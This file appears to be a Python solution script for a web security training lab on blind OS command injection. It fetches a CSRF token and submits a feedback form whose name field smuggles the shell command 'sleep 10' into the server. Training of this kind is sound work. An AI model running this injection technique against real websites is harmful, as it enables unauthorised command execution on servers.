# python os_command_injection_solution_2.py -t https://0a1d009a04d0f34980bc539900e800fe.web-security-academy.net/ --proxy http://127.0.0.1:8080

import requests
import re
import urllib.parse
import argparse
import urllib3

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

class OSCommandInjectionExploit:
    def __init__(self, target_url, proxy=None):
        self.url = target_url.rstrip('/')
        self.session = requests.Session()

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")
            self.session.proxies = {
                "http": proxy,
                "https": proxy
            }
            # Bắt buộc tắt xác minh SSL khi dùng Proxy (Burp)
            self.session.verify = False

    def extract_csrf_token(self, html_text):
        """This function extract csrf token"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        if match:
            return match[0]
        return None

    def exploit(self):
        get_feedback_url = self.url + '/feedback'
        res_get_feedback = self.session.get(get_feedback_url)

        csrf_token = self.extract_csrf_token(res_get_feedback.text)

        post_feedback_url = self.url + '/feedback/submit'
        post_feedback_data = {
            "csrf": csrf_token,
            "name": "test\"; sleep 10 #", # Payload OS Command Injection
            "email": "test@gmail.com",
            "subject": "test",
            "message": "test"
        }

        res_post_feedback = self.session.post(post_feedback_url, data=post_feedback_data)

        return res_post_feedback.text

def main():
    parser = argparse.ArgumentParser(description="Lab: Blind OS command injection with time delays")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()
    
    exploit_bot = OSCommandInjectionExploit(args.target, args.proxy)

    results = exploit_bot.exploit()
    print(f"\n[*] Results exploit")
    print(results)

if __name__ == "__main__":
    main()

